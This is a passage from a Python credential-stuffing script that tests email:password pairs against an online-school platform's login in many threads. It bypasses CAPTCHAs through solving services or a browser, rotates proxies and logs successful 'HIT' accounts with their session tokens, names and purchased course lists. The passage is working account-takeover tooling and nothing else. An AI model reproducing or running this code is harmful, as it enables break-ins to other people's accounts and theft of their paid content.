                                   args.action, args.proxy, args.captcha_timeout, args.verify)
        if rtoken_mode == "twocaptcha":
            return solve_twocaptcha(args.captcha_key, args.site_url, args.site_key,
                                    args.action, args.proxy, args.captcha_timeout, args.verify)
        if rtoken_mode == "browser":
            return solve_browser(args.site_url, args.site_key, args.action,
                                 headless=not args.browser_headful,
                                 timeout=args.captcha_timeout, proxy=args.proxy)
        if rtoken_mode == "webkit":
            return solve_webkit(args.site_url, args.site_key, args.action, args.captcha_timeout)
        return "", "unknown rtoken mode"

    def worker():
        while True:
            item = q.get()
            if item is None:
                q.task_done()
                break
            email, password = item
            try:
                rtoken, rerr = fetch_rtoken()
                if rerr:
                    with lock:
                        stats["bad"] += 1
                    out("CAPTCHA-ERR | %s:%s | %s" % (email, password, rerr))
                    q.task_done()
                    continue

                device_id = str(uuid.uuid4())
                res = do_login(email, password, args.school_id, rtoken, device_id,
                               args.proxy, args.timeout, args.verify, origin, referer)
                if res["ok"]:
                    token = res["token"]
                    info = res["info"] or {}
                    if ids:
                        products = do_products(token, args.school_id, ids, args.proxy,
                                               args.timeout, args.verify, origin, referer)
                        courses = [p["title"] for p in products]
                        course_label = "products"
                        expiry_map = {}
                    else:
                        detailed = do_enrolled_courses_detailed(
                            token, args.school_id, args.proxy, args.timeout,
                            args.verify, origin, referer)
                        courses = [d["title"] for d in detailed]
                        expiry_map = {d["title"]: (d.get("expiry"), d.get("expired")) for d in detailed}
                        course_label = "enrolled"
                    name = info.get("name") or ""
                    with lock:
                        stats["hit"] += 1
                    line = "HIT | %s:%s" % (email, password)
                    if name:
                        line += " | name=%s" % name
                    line += "\n      token=%s" % token
                    if courses:
                        if expiry_map:
                            items = []
                            for t in courses:
                                exp, is_exp = expiry_map.get(t, (None, False))
                                tag = " EXPIRED" if is_exp else ""
                                items.append("%s [expires: %s%s]" % (t, exp or "N/A", tag))
                            line += "\n      %s(%d): %s" % (course_label, len(courses),
                                                            ", ".join(items))
                        else:
                            line += "\n      %s(%d): %s" % (course_label, len(courses),
                                                            ", ".join(courses))
                    else:
                        line += "\n      %s: none" % course_label
                    out(line)
                else:
                    with lock:
                        stats["bad"] += 1
                    if args.show_bad:
                        out("BAD | %s:%s | %s" % (email, password, res["reason"]))
            except Exception as e:
                with lock:
                    stats["bad"] += 1
                if args.show_bad:
                    out("ERR | %s:%s | %r" % (email, password, e))
            q.task_done()

    threads = []
    for _ in range(max(1, args.threads)):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        threads.append(t)

    q.join()
    for _ in threads:
        q.put(None)
    for t in threads:
        t.join()

    print("Done. HIT=%d  BAD=%d" % (stats["hit"], stats["bad"]))


if __name__ == "__main__":
    main()
